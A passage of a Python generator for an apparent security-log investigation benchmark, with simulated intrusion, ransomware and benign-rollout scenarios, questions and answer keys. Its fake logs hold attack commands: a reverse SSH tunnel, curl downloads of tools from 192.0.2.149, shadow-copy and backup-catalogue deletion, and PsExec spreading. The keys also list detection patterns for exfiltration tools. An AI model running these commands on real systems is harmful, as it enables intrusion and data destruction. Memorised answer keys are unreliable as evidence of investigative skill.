        log.sshd(at("11:19:20") + timedelta(seconds=s), depot,
                 f"Failed password for i.tennant from {build.ip} port {port} ssh2")
    log.sshd(at("11:19:31"), depot, f"Connection closed by authenticating user i.tennant {build.ip} port {port} [preauth]")
    ssh(log, "11:20:27", depot, "drawoffice", build.ip, 9.5, "password", fails=1)
    copy = ssh(log, "11:35:14", build, "i.tennant", lab, 0.8, by="shell2", image=SCP, tty=False,
               args=f"i.tennant@{build.ip}:/tmp/driver-set.tgz {me}Downloads\\")
    lab.make(at("11:35:21"), copy, me + "Downloads\\driver-set.tgz")
    keygen = lab.start(at("11:39:40"), S32 + "OpenSSH\\ssh-keygen.exe", by="shell2",
                       cmd=f"ssh-keygen.exe -t ed25519 -f {me}.ssh\\id_spare")
    lab.make(at("11:39:44"), keygen, me + ".ssh\\id_spare")
    lab.make(at("11:39:44.3"), keygen, me + ".ssh\\id_spare.pub")
    second = lab.start(at("11:41:05"), SSH, by="shell2",
                       cmd=f"ssh.exe -N -R 4700:10.126.2.11:3389 ferry@192.0.2.171 -p 443 -i {me}.ssh\\id_spare")
    lab.net(at("11:41:06"), second, "192.0.2.171", 443)
    lab.start(at("11:44:19"), S32 + "tsdiscon.exe", by="shell2", cmd="tsdiscon.exe")

    rows = log.rows()
    away = [i for i, r in enumerate(rows) if at("11:00") < time_of(r, 2026) < at("12:00")]
    to_build = part(rows, ["cra-build", "10.126.3.20"], any_of=("i.tennant@10.126.3.20", "publickey for i.tennant from"))
    to_build.lines = [i for i in to_build.lines if i in away]  # the engineer's own logins look the same
    parts = {
        "tunnel": part(rows, ["4100:", "evening.cmd"], "CRA-LAB-11", "EventID=1 ", any_of=("-R 4100:", "evening.cmd")),
        "entry": part(rows, ["rdpclip", "3389"], "CRA-LAB-11", any_of=("rdpclip", "DestinationPort=3389")),
        "snoop": part(rows, ["findstr", "servers.txt"], "CRA-LAB-11", "EventID=1 ", any_of=("findstr.exe", "servers.txt")),
        "second_tunnel": part(rows, ["192.0.2.171", "id_spare"], "CRA-LAB-11", any_of=("192.0.2.171", "id_spare")),
        "build_login": to_build,
        "depot_login": part(rows, ["drawoffice"], "cra-depot sshd", "password for drawoffice"),
    }
    goals = [
        Goal("home-address-f", "value", "203.0.113.58 keeps turning up in the firewall statistics. Which PC is talking to "
             "it, and what is that connection for?",
             "CRA-LAB-11, user i.tennant: a script evening.cmd keeps ssh.exe connected to it on port 443 as ivo (started "
             "08:45, 10:24, 12:36) with -R 4100:10.126.2.11:3389, a reverse tunnel that opens this PC's remote desktop to "
             "that machine.", ["tunnel"], value="203.0.113.58"),
        Goal("home-depot-f", "value", "Everybody is supposed to use keys on cra-depot, but somebody got in there with a "
             "typed password this morning. Who, and coming from where?",
             "drawoffice, from 10.126.3.20 (cra-build), at 11:20 after one failed try; just before, two passwords for "
             "i.tennant had failed from the same address.", ["depot_login"], value="cra-depot"),
        Goal("home-desktop-f", "open", "Can people on the internet get to the desktop of one of our PCs, and has it "
             "actually happened today?",
             "Yes: ssh.exe on CRA-LAB-11 keeps a reverse tunnel (-R 4100:10.126.2.11:3389) to 203.0.113.58, and at 11:03 "
             "that ssh.exe connected to the PC's own port 3389 and rdpclip.exe started, so a remote desktop session came in "
             "through it. The second tunnel, opened to 192.0.2.171 at 11:41, offers the same.", ["tunnel", "entry"]),
        Goal("home-workshop-f", "open", "One of our engineers was in a workshop from 10:40 to noon and says his PC had been "
             "used when he came back. What was done on it while he was away?",
             "On CRA-LAB-11 between 11:03 and 11:44: a remote desktop session, a search for passwords with findstr.exe, "
             "servers.txt opened, logins to cra-build, driver-set.tgz copied down, a new key id_spare made and a second "
             "tunnel opened to 192.0.2.171 as ferry.", ["snoop", "second_tunnel"]),
        Goal("home-servers-f", "cross", "How deep into the Linux servers did the intruder get, and by which "
             "stepping stones?",
             "From CRA-LAB-11 (10.126.2.11) with i.tennant's key to cra-build at 11:12, and from cra-build (10.126.3.20) to "
             "cra-depot, where the password of drawoffice worked at 11:20.", ["build_login", "depot_login"]),
        Goal("home-scanner-f", "none", "Did whoever was at work here also switch off the virus protection, or make an "
             "exception in it for himself?", "No. Nothing stops or reconfigures Defender on any PC; it only runs its usual "
             "signature updates and scans, also on CRA-LAB-11 during and after the visit.",
             absent=["MpPreference", "DisableRealtime", "RemoveDefinitions", r"\bsc(\.exe)?\"? +(stop|config|delete)",
                     r"\bnet1?(\.exe)?\"? +stop", "taskkill", r"\breg(\.exe)?\"? +add", "Stop-Service", "SecurityHealth"],
             about=["virus", "defender", "protection", "exclusion", "msmpeng"]),
    ]
    story = ("An engineer's PC, CRA-LAB-11, keeps a reverse SSH tunnel to his machine at home (203.0.113.58) so that he can "
             "use its desktop from there. While he is in a workshop somebody comes in through it, searches his documents "
             "for passwords, goes on to cra-build with his key and to cra-depot as drawoffice, copies driver-set.tgz down, "
             "and leaves a second tunnel to 192.0.2.171.")
    return Scenario("home_tunnel", story, ("2026-11-18 08:30", "2026-11-18 13:00"), rows, parts, goals)


def locked_files(seed: int = 6303) -> Scenario:
    log = EvalLog(seed, datetime(2026, 11, 16))
    rng = log.rng
    at = lambda text: clock(log, text)  # noqa: E731
    site = Site("TARNBECK", "10.131.5.5", "10.131.5.12", ("10.131.5.7", 443), OFFICE + "OUTLOOK.EXE",
                [("10.131.5.8", 3128)], "10.131.5.9", "chrome", PF + "Vetledger\\vetledger.exe", ("10.131.5.22", 1433),
                ["purchase-order", "price-list", "vaccine-stock", "delivery-note", "returns", "farm-accounts",
                 "invoice-run"])
    portal = Desk(log, site, "TARN-PORTAL", "10.131.5.10", "svc-portal")
    share = Desk(log, site, "TARN-FS", "10.131.5.12", "svc-files")
    ord1 = Desk(log, site, "TARN-ORD-01", "10.131.2.21", "k.abbeywell")
    ord4 = Desk(log, site, "TARN-ORD-04", "10.131.2.24", "r.finnick")
    ledg = Desk(log, site, "TARN-LEDG-2", "10.131.2.32", "u.solway")
    adm = Desk(log, site, "TARN-ADM-1", "10.131.2.5", "g.thorncott")
    vault, mailgw = Host("tarn-bkp", "10.131.5.30"), Host("tarn-mailgw", "10.131.5.31")
    begin, end, locked = at("7:30"), at("11:30"), at("9:39")

    # ordinary work
    for desk, first in [(ord1, "7:51"), (ord4, "8:04"), (ledg, "7:30"), (adm, "8:17")]:
        desk.workday(begin, end, [(at(first), end)], (75, 225), None if desk is adm else locked)
    for desk in (portal, share):
        desk.workday(begin, end, pace=(140, 400))
    portal.run("w3wp", S32 + "inetsrv\\w3wp.exe")
    t = begin + timedelta(seconds=50)
    while t < end - timedelta(seconds=30):
        what = rng.choice(["sql", "sql", "upload", "dll"])
        if what == "sql":
            portal.net(t, "w3wp", "10.131.5.22", 1433)
        elif what == "upload":
            portal.make(t, "w3wp", f"C:\\inetpub\\petorders\\uploads\\rx-{rng.randrange(20000, 29999)}.pdf")
        else:
            portal.load(t, "w3wp", S32 + "inetsrv\\" + rng.choice(["iiscore.dll", "static.dll", "gzip.dll", "authsspi.dll"]))
        t += timedelta(seconds=rng.uniform(180, 420))
    t = begin + timedelta(minutes=4)
    while t < locked:
        share.make(t, "System", f"D:\\Shares\\{rng.choice(['Orders', 'Stock', 'Accounts'])}\\{share.doc()}")
        t += timedelta(seconds=rng.uniform(240, 600))
    for when in ["7:46:10", "8:26:10", "9:06:10", "9:46:10", "10:26:10", "11:06:10"]:
        ssh(log, when, vault, "nightpull", share, rng.uniform(1, 4), by="sched", image=PF86 + "cwRsync\\bin\\rsync.exe",
            args="-a /cygdrive/d/Shares nightpull@10.131.5.30:/srv/copies", tty=False)
    job(log, vault, "tapewatch", "10.131.5.40", "7:38:20", "11:28", 24)
    job(log, mailgw, "mailstat", "10.131.5.41", "7:33:45", "11:28", 18)
    ssh(log, "8:33:20", mailgw, "g.thorncott", adm, 17, "password", fails=1)
    ssh(log, "8:58:05", vault, "g.thorncott", adm, 6)
    ssh(log, "10:06:41", vault, "g.thorncott", adm, 38)
    ssh(log, "10:52:13", mailgw, "g.thorncott", adm, 10)
    ssh(log, "9:13:27", mailgw, "n.prowse", "10.131.2.77", 8)
    ssh(log, "10:21:30", mailgw, "c.helmsley", "10.131.8.15", 6)
    mistype(log, "10:51:20", mailgw, "g.thorncot", adm)
    once(log, [
        (ledg, "7:41:16", "explorer", PF86 + "CheqScan\\cheqscan.exe", "", ("load", PF86 + "CheqScan\\twaincs.dll")),
        (share, "7:54:38", "services", PF + "RaidLens\\raidlens.exe", "--status"),
        (ord1, "7:59:12", "explorer", PF + "MouseTune\\mousetune.exe", ""),
        (portal, "8:05:50", "sched", PF + "ZipLog\\ziplog.exe", "--older-than 30"),
        (ord4, "8:12:25", "explorer", S32 + "DpiScaling.exe", ""),
        (ledg, "8:27:44", "explorer", S32 + "printui.exe", "/il"),
        (ord1, "8:39:31", "mail", PF + "Windows NT\\Accessories\\wordpad.exe", f'"{ord1.home}Downloads\\kennel-flyer.rtf"'),
        (adm, "8:48:08", "explorer", S32 + "winver.exe", ""),
        (ord4, "9:02:56", "browser", ord4.home + "Downloads\\LabelSizesSetup.exe", "",
         ("make", PF + "LabelSizes\\a7-round.lst")),
        (ledg, "9:10:40", "app", PF + "Vetledger\\lhelp.exe", "year-end"),
        (adm, "9:31:19", "explorer", S32 + "resmon.exe", ""),
        (adm, "9:55:02", "explorer", S32 + "mobsync.exe", ""),
        (ord4, "10:24:47", "explorer", S32 + "StikyNot.exe", ""),
        (ord1, "10:43:33", "explorer", S32 + "cttune.exe", ""),
        (ledg, "10:53:09", "sched", PF86 + "CheqScan\\csupdate.exe", "/quiet", ("net", "10.131.5.8", 3128)),
        (portal, "11:02:28", "sched", S32 + "lpremove.exe", ""),
        (adm, "11:11:52", "explorer", PF + "Greenshot\\Greenshot.exe", "")])
    adm.net(at("8:43:17"), "browser", "10.131.0.2", 80)
    ledg.make(at("8:52:06"), "browser", ledg.home + "Downloads\\cheque-stock-form.zip")
    ord1.load(at("8:21:39"), "explorer", PF + "TagView\\tagview.dll", signed=False)

    # the way in: a page among the uploads of the order portal
    pd = "C:\\ProgramData\\"
    portal.make(at("8:14:22"), "w3wp", "C:\\inetpub\\petorders\\uploads\\label7.aspx")
    for when, command in [("8:16:20", "whoami"), ("8:19:03", "type C:\\inetpub\\petorders\\web.config")]:
        cmd = portal.start(at(when), S32 + "cmd.exe", cmd=f"cmd.exe /c {command}", by="w3wp")
        if command == "whoami":
            portal.start(at(when) + timedelta(seconds=0.4), S32 + "whoami.exe", cmd="whoami", by=cmd)
    for when, name in [("8:31:05", "oxcart.exe"), ("8:31:48", "PsExec64.exe"), ("8:32:30", "plink.exe")]:
        line, t = f"curl.exe -s -o {pd}{name} http://192.0.2.149/{name}", at(when)
        cmd = portal.start(t, S32 + "cmd.exe", cmd=f"cmd.exe /c {line}", by="w3wp")
        curl = portal.start(t + timedelta(seconds=0.3), S32 + "curl.exe", cmd=line, by=cmd)
        portal.net(t + timedelta(seconds=0.8), curl, "192.0.2.149", 80)
        portal.make(t + timedelta(seconds=1.4), curl, pd + name)
    # the backup server, then the restore points, then the files
    ssh(log, "9:08:42", vault, "vaultkeep", portal, 6.5, "password", fails=2, by="w3wp", image=pd + "plink.exe",
        args=f"-batch -l vaultkeep 10.131.5.30 -m {pd}v.txt")
    for start, program in [("9:24", "vssadmin.exe Delete Shadows /All /Quiet"), ("9:40", f"-d -c {pd}oxcart.exe")]:
        locking = "oxcart" in program
        batch = portal.start(at(start + ":03"), S32 + "cmd.exe", by="w3wp",
                             cmd=f"cmd.exe /c {pd}{'round2' if locking else 'round1'}.cmd")
        for desk, second in [(share, 12), (ord1, 18), (ledg, 25), (ord4, 31)]:
            t = at(f"{start}:{second}")
            later = lambda s, t=t: t + timedelta(seconds=s)  # noqa: E731
            push = portal.start(t, pd + "PsExec64.exe", cmd=f"PsExec64.exe \\\\{desk.ip} -s {program}", by=batch)
            portal.net(later(0.5), push, desk.ip, 445)
            desk.make(later(1), "System", "C:\\Windows\\PSEXESVC.exe")
            service = desk.start(later(1.6), "C:\\Windows\\PSEXESVC.exe", by="services")
            if not locking:
                desk.start(later(2.1), S32 + "vssadmin.exe", cmd=program, by=service)
                continue
            desk.make(later(2), "System", "C:\\Windows\\oxcart.exe")
            ox = desk.start(later(2.6), "C:\\Windows\\oxcart.exe", cmd="oxcart.exe", by=service)
            desk.load(later(2.9), ox, S32 + "RstrtMgr.dll")
            t = later(4)
            for folder in ([f"D:\\Shares\\{d}\\" for d in ("Orders", "Stock", "Accounts")] if desk is share
                           else [desk.home + "Documents\\", desk.home + "Desktop\\"]):
                for _ in range(3 if "Desktop" in folder else rng.randrange(9, 13)):
                    t += timedelta(seconds=rng.uniform(1, 6))
                    desk.make(t, ox, f"{folder}{desk.doc()}.oxbow")
                desk.make(t + timedelta(seconds=0.4), ox, folder + "FILES-ARE-CLOSED.txt")
        if not locking:
            t = at("9:25:20")
            push = portal.start(t, pd + "PsExec64.exe", by=batch,
                                cmd="PsExec64.exe \\\\10.131.5.12 -s wbadmin.exe DELETE CATALOG -quiet")
            portal.net(t + timedelta(seconds=0.5), push, share.ip, 445)
            service = share.start(t + timedelta(seconds=1.6), "C:\\Windows\\PSEXESVC.exe", by="services")
            share.start(t + timedelta(seconds=2.1), S32 + "wbadmin.exe", cmd="wbadmin.exe DELETE CATALOG -quiet", by=service)
    ord1.start(at("9:48:27"), S32 + "notepad.exe", f'"{ord1.home}Desktop\\FILES-ARE-CLOSED.txt"')

    rows = log.rows()
    parts = {
        "foothold": part(rows, ["label7.aspx", "whoami", "web.config"], "TARN-PORTAL", "w3wp.exe",
                         any_of=("label7.aspx", "cmd.exe /c whoami", "web.config")),
        "download": part(rows, ["curl.exe"], "TARN-PORTAL", "curl.exe"),
        "vault_login": part(rows, ["vaultkeep"], "vaultkeep"),
        "restore_points": part(rows, ["vssadmin", "wbadmin"], "EventID=1 ", "ParentImage=C:\\Windows\\PSEXESVC.exe",
                               any_of=("vssadmin", "wbadmin")),
        "push": part(rows, ["PsExec64", "PSEXESVC"], "EventID=1 ",
                     any_of=("\\PsExec64.exe CommandLine", "\\PSEXESVC.exe CommandLine")),
        "runs": part(rows, ["oxcart.exe"], "EventID=1 ", "CommandLine=oxcart.exe "),
        "notes": part(rows, ["oxcart.exe"], "EventID=11 ", "FILES-ARE-CLOSED.txt"),
    }
    goals = [
        Goal("locked-note-f", "value", "Several people have found a text called FILES-ARE-CLOSED.txt among their documents. "
             "What put it there, and on which machines is it?",
             "oxcart.exe (C:\\Windows\\oxcart.exe, as SYSTEM) wrote it from 09:40 on TARN-FS, TARN-ORD-01, TARN-LEDG-2 and "
             "TARN-ORD-04, next to the files it left with the ending .oxbow.", ["notes"], value="FILES-ARE-CLOSED.txt"),
        Goal("locked-address-f", "value", "Our provider put 192.0.2.149 on today's warning list. Did one of ours get "
             "anything from there?",
             "Yes: TARN-PORTAL, as svc-portal, fetched oxcart.exe, PsExec64.exe and plink.exe from it with curl.exe between "
             "08:31 and 08:33 into C:\\ProgramData.", ["download"], value="192.0.2.149"),
        Goal("locked-backups-f", "open", "Can we count on our backups? I want to know what happened to the restore points "
             "and on the backup server before the documents became unreadable.",
             "At 09:24 vssadmin.exe deleted the shadow copies on TARN-FS, TARN-ORD-01, TARN-LEDG-2 and TARN-ORD-04, and at "
             "09:25 wbadmin.exe the backup catalogue on TARN-FS. At 09:08 vaultkeep had logged in to tarn-bkp with a "
             "password from TARN-PORTAL (10.131.5.10); what was done there does not show, so those copies must be checked.",
             ["restore_points", "vault_login"]),
        Goal("locked-origin-f", "open", "Where did the trouble with the unreadable documents begin? Find the first machine "
             "and the way the attacker got a foothold on it.",
             "On TARN-PORTAL: at 08:14 the web server process w3wp.exe wrote label7.aspx into the order portal's uploads, "
             "and from 08:16 w3wp.exe started cmd.exe with whoami and read web.config.", ["foothold"]),
        Goal("locked-spread-f", "cross", "By what means did the locking program travel between machines, and which "
             "computers ended up running it?",
             "PsExec64.exe on TARN-PORTAL (as svc-portal) pushed it over port 445 at 09:40; PSEXESVC.exe then started "
             "oxcart.exe on TARN-FS, TARN-ORD-01, TARN-LEDG-2 and TARN-ORD-04. TARN-ADM-1 was not hit, and TARN-PORTAL only "
             "holds the copy.", ["push", "runs"]),
        Goal("locked-carried-off-f", "none", "Before everything was locked, did the attackers carry off company files, say "
             "with a sync client or a file transfer tool?",
             "The events show none: the only outside address contacted, 192.0.2.149, was used to fetch tools, and the only "
             "copying program is rsync.exe, the file server's regular copy to the company's own tarn-bkp.",
             absent=["rclone|winscp|filezilla|megasync|dropbox|onedrive|googledrive|syncthing",
                     r"\b(scp|pscp|sftp|ftp)\.exe",
                     r"curl\.exe.{0,90} (-T|-F|--upload|--data)", r"DestinationPort=(20|21|989|990)\b",
                     r"DestinationIp=(203\.0\.113|192\.0\.2)\.(?!149\b)", r"\.(7z|rar)\b"],
             about=["carried", "exfiltrat", "upload", "sync", "transfer", "stolen", "copied out"]),
    ]
    story = ("A page uploaded to the order portal lets an outsider run commands on TARN-PORTAL as svc-portal, an account "
             "with rights on every Windows host. He fetches three tools from 192.0.2.149, logs in to the backup server "
             "tarn-bkp as vaultkeep, deletes the restore points on the file server and three PCs with PsExec, and then has "
             "oxcart.exe lock the files there (.oxbow) and leave FILES-ARE-CLOSED.txt. The administrator's PC is spared.")
    return Scenario("locked_files", story, ("2026-11-16 07:30", "2026-11-16 11:30"), rows, parts, goals)


def new_branch(seed: int = 6404) -> Scenario:
    log = EvalLog(seed, datetime(2026, 11, 19))
    rng = log.rng
    at = lambda text: clock(log, text)  # noqa: E731
    site = Site("MARLTHWAITE", "10.137.3.4", "10.137.3.12", ("10.137.3.7", 443), OFFICE + "OUTLOOK.EXE",
                [("10.137.3.8", 8080)], "10.137.3.9", "edge", PF + "Tellerbook\\tellerbook.exe", ("10.137.3.20", 8443),
                ["opening-checklist", "savings-rates", "key-register", "seating-plan", "mortgage-leaflet", "till-balance"])
    it = Desk(log, site, "MT-HQ-IT1", "10.137.2.10", "o.fairlie")
    tell = Desk(log, site, "MT-HQ-TELL2", "10.137.2.32", "b.lindgate")
    quay = [Desk(log, site, f"MT-QUAY-0{n}", f"10.137.40.{10 + n}", user)
            for n, user in enumerate(["w.eastlake", "d.harcombe", "p.yarrow", "quayspare"], 1)]
    core, vpn, branch = Host("mt-core", "10.137.3.5"), Host("mt-vpn2", "10.137.9.2"), Host("mt-branchsrv", "10.137.40.5")
    begin, end = at("8:00"), at("12:30")

    # ordinary work; the new PCs show up when they are unpacked, their users when the branch is ready
    it.workday(begin, end, [(begin, end)], (75, 215))
    tell.workday(begin, end, [(at("8:19"), end)], (75, 215))
    for desk, unpacked, user in zip(quay, ["8:33", "8:59", "9:26", "9:52"], ["10:56", "11:07", "11:15", ""]):
        desk.workday(at(unpacked), end, [(at(user), end)] if user else [], (95, 270))
    job(log, core, "ratesync", "10.137.3.31", "8:06:30", "12:28", 22)
    job(log, branch, "clockcheck", "10.137.3.32", "8:11:15", "12:28", 26)
    ssh(log, "8:21:40", core, "o.fairlie", it, 12)
    ssh(log, "9:16:22", core, "o.fairlie", it, 5, "password", fails=1)
    ssh(log, "11:36:08", branch, "o.fairlie", it, 21)
    ssh(log, "10:39:51", core, "h.stannard", "10.137.2.61", 7)
    ssh(log, "12:07:34", branch, "l.greaves", "10.137.41.8", 9)
    mistype(log, "11:35:20", branch, "o.farlie", it)
    once(log, [
        (it, "8:09:14", "explorer", S32 + "mmc.exe", "dsa.msc"),
        (tell, "8:25:37", "explorer", PF + "NoteCount\\notecount.exe", "--port COM3",
         ("load", PF + "NoteCount\\ncserial.dll")),
        (tell, "8:47:10", "mail", S32 + "write.exe", f'"{tell.home}Downloads\\canteen.rtf"'),
        (it, "8:54:26", "explorer", S32 + "SystemPropertiesPerformance.exe", ""),
        (tell, "9:13:42", "app", S32 + "calc.exe", ""),
        (it, "9:21:05", "explorer", PF + "CableMap\\cablemap.exe", "quay-street.cmap"),
        (tell, "9:44:33", "explorer", S32 + "eudcedit.exe", ""),
        (it, "9:52:48", "shell", PF86 + "PortQryV2\\portqry.exe", "-n 10.137.40.30 -e 9100", ("net", "10.137.40.30", 9100)),
        (tell, "10:08:19", "browser", PF + "VideoLAN\\VLC\\vlc.exe", f'"{tell.home}Downloads\\counter-training.mp4"'),
        (quay[1], "10:21:36", "services", PF + "FingerReader\\frfirmware.exe", "--check"),
        (tell, "10:36:54", "sched", PF86 + "Common Files\\Java\\Java Update\\jucheck.exe", "-auto",
         ("net", "10.137.3.8", 8080)),
        (quay[0], "11:21:29", "explorer", S32 + "tabcal.exe", ""),
        (quay[2], "11:33:15", "explorer", S32 + "control.exe", "/name Microsoft.Mouse"),
        (quay[1], "11:40:50", "mail", PF + "Windows Photo Viewer\\ImagingDevices.exe", ""),
        (it, "11:47:31", "explorer", S32 + "MdSched.exe", ""),
        (tell, "11:55:18", "explorer", PF + "Common Files\\microsoft shared\\ink\\mip.exe", ""),
        (quay[3], "12:02:44", "sched", S32 + "tzsync.exe", ""),
        (quay[0], "12:12:07", "browser", S32 + "fontview.exe", f'"{quay[0].home}Downloads\\MarlSans.ttf"'),
        (it, "12:20:25", "explorer", S32 + "sigverif.exe", "")])
    tell.make(at("10:52:40"), "browser", tell.home + "Downloads\\parking-quay-street.png")
    it.load(at("11:24:13"), "explorer", PF + "CableMap\\cmapthumb.dll", signed=False)

    # four new PCs in a row, each pushed from the IT desk
    for desk, when in zip(quay, ["8:38:12", "9:04:40", "9:31:25", "9:57:08"]):
        t = at(when)
        push = it.start(t, PF + "DeskRoll\\deskroll.exe", cmd=f"deskroll.exe push --target {desk.ip} --profile teller")
        it.net(t + timedelta(seconds=2), push, desk.ip, 5985)
        t += timedelta(seconds=9)
        agent = desk.start(t, "C:\\Windows\\Temp\\deskroll.exe", "--agent", by="services")
        desk.net(t + timedelta(seconds=3), "System", site.files, 445)
        script = desk.start(t + timedelta(seconds=12), POWERSHELL, by=agent,
                            cmd="powershell.exe -ExecutionPolicy Bypass -File \\\\10.137.3.12\\pkgs\\branch-setup.ps1")
        desk.start(t + timedelta(seconds=31), S32 + "netsh.exe", cmd="netsh.exe advfirewall import teller.wfw", by=script)
        desk.start(t + timedelta(seconds=44), S32 + "cscript.exe", cmd="cscript.exe slmgr.vbs /ato", by=script)
        t += timedelta(seconds=70)
        for package, made in [("tellerbook", "Tellerbook\\tellerbook.exe"),
                              ("office-std", "Microsoft Office\\root\\Office16\\WINWORD.EXE"),
                              ("cardreader", "CardReader\\crdrv.sys"), ("queueboard", "Queueboard\\qboard.exe")]:
            msi = desk.start(t, S32 + "msiexec.exe", by=agent,
                             cmd=f"msiexec.exe /i \\\\10.137.3.12\\pkgs\\{package}.msi /qn")
            desk.make(t + timedelta(seconds=rng.uniform(15, 40)), msi, PF + made)
            t += timedelta(seconds=rng.uniform(60, 130))
    # the VPN box is exchanged: the new one is set up, and the link check comes from its address afterwards
    job(log, core, "linkwatch", "10.137.9.1", "8:02:10", "10:04", 12)
    ssh(log, "10:04:35", vpn, "installer", it, 13, "password", fails=1)
    for s in (0, 14, 31):
        log.sshd(at("10:12:05") + timedelta(seconds=s), vpn, f"Connection closed by 10.137.9.1 port {log.port()} [preauth]")
    ssh(log, "10:19:10", vpn, "o.fairlie", it, 5)
    job(log, core, "linkwatch", "10.137.9.2", "10:25:30", "12:28", 12)
    job(log, vpn, "confkeep", "10.137.3.33", "10:27:40", "12:28", 25)
    # load test of the teller service
    test = it.start(at("10:28:07"), "C:\\Tools\\pacegauge\\pacegauge.exe", by="shell",
                    cmd="pacegauge.exe --target https://10.137.3.20:8443/ --users 40 --minutes 3")
    t = at("10:28:09")
    while t < at("10:31:09"):
        it.net(t, test, "10.137.3.20", 8443)
        t += timedelta(seconds=rng.uniform(1.4, 3.4))
    it.make(at("10:31:14"), test, "C:\\Tools\\pacegauge\\report-quay.html")
    # staff accounts go to the branch server
    export = it.start(at("10:43:20"), S32 + "csvde.exe", by="shell",
                      cmd="csvde.exe -f C:\\Rollout\\quay-staff.csv -d OU=Quay,DC=marlthwaite,DC=example")
    it.net(at("10:43:21"), export, site.dns, 389)
    it.make(at("10:43:23"), export, "C:\\Rollout\\quay-staff.csv")
    ssh(log, "10:46:02", branch, "acctmove", it, 0.4, "password", image=SCP, tty=False,
        args="-F C:\\Rollout\\move.cfg C:\\Rollout\\quay-staff.csv newbranch:/var/tmp/")
    ssh(log, "10:47:30", branch, "acctmove", it, 9, "password", args="-F C:\\Rollout\\move.cfg newbranch")
    # first day with a new password
    ssh(log, "11:14:22", branch, "w.eastlake", quay[0], 6, "password", fails=4)
    ssh(log, "11:26:48", branch, "p.yarrow", quay[2], 4, "password", fails=2)

    rows = log.rows()
    parts = {
        "load_test": part(rows, ["pacegauge"], "pacegauge.exe"),
        "rollout": part(rows, ["deskroll"], "EventID=1 ", "deskroll.exe"),
        "export": part(rows, ["csvde", "quay-staff.csv"], "MT-HQ-IT1", any_of=("csvde.exe", "quay-staff.csv")),
        "account_login": part(rows, ["acctmove"], "mt-branchsrv sshd", "for acctmove from"),
    }
    n = len(lines_where(rows, lambda r: "EventID=3 " in r and "pacegauge.exe" in r))
    goals = [
        Goal("branch-flood-f", "value", "Monitoring shows a burst of connections to 10.137.3.20 at about half past ten. Is "
             "somebody attacking it?",
             f"No: pacegauge.exe, a load test started by o.fairlie on MT-HQ-IT1, made {n} connections to its port 8443 from "
             "10:28 to 10:31 and then wrote a report. The other connections are tellerbook.exe at its usual pace.",
             ["load_test"], value="10.137.3.20"),
        Goal("branch-installs-f", "open", "Scripts and silent installs ran on one new PC after another this morning. Is "
             "this a planned setup, or something spreading by itself?",
             "A planned setup: o.fairlie ran deskroll.exe on MT-HQ-IT1 once for each of MT-QUAY-01 to MT-QUAY-04 (08:38, "
             "09:04, 09:31, 09:57); its agent ran the same branch-setup.ps1 and the same four packages from the file server "
             "on each. No new PC started anything on another.", ["rollout"]),
        Goal("branch-accounts-f", "cross", "Staff accounts have appeared on the new branch's Linux server. Who brought "
             "them there, from which PC, and under which login did they arrive?",
             "o.fairlie on MT-HQ-IT1 exported them with csvde.exe to quay-staff.csv at 10:43, copied the file to "
             "mt-branchsrv with scp as acctmove at 10:46 and logged in there as acctmove at 10:47, from 10.137.2.10.",
             ["export", "account_login"]),
        Goal("branch-warned-address-f", "none", "The banking association circulated 203.0.113.99 as hostile this morning. "
             "Have we had any contact with it?", "No. No host connected to it and no login came from it.",
             value="203.0.113.99", absent=[r"203\.0\.113\."], about=["203.0.113.99"]),
        Goal("branch-codes-f", "none", "A teller claims a list named safe-codes.xlsx was lying on one of the PCs. Was such "
             "a file ever saved or opened there?", "No. No file of that name was created or opened on any host.",
             value="safe-codes.xlsx", absent=["safe[-_ ]?codes?", r"codes?[^ \\]*\.(xls|csv|doc|pdf|txt)"],
             about=["safe-codes", "safe codes"]),
        Goal("branch-outside-login-f", "none", "With the VPN box being swapped I am nervous: did anybody from outside the "
             "company manage to log in to a Linux server?", "No. Every login on mt-core, mt-vpn2 and mt-branchsrv came from "
             "an internal 10.137 address.",
             absent=[r"sshd\[\d+\]:.* (from|user \S+|by) (?!10\.137\.)\d+\.\d+\.\d+\.\d+"],
             about=["outside", "external", "internet", "public address"]),
    ]
    story = ("Nothing bad happens. Marl & Thwaite opens its Quay Street branch: o.fairlie sets up MT-QUAY-01 to -04 one "
             "after another from MT-HQ-IT1 with deskroll.exe, puts the new VPN box mt-vpn2 in place of the old one, "
             "load-tests the teller service with pacegauge.exe, and copies the staff accounts to mt-branchsrv as acctmove. "
             "Two of the new staff mistype their first passwords there.")
    return Scenario("new_branch", story, ("2026-11-19 08:00", "2026-11-19 12:30"), rows, parts, goals)


SCENARIOS = (lobby_pc, home_tunnel, locked_files, new_branch)


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    ap.add_argument("--out", type=Path, default=Path("data/eval3"))
    args = ap.parse_args(argv)
    made = [make() for make in SCENARIOS]
    if bad := problems(made):
        print("\n".join(bad))
        return 1
    for sc in made:
        write(args.out, sc)
        print(f"wrote {len(sc.rows)} lines to {args.out / sc.name}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
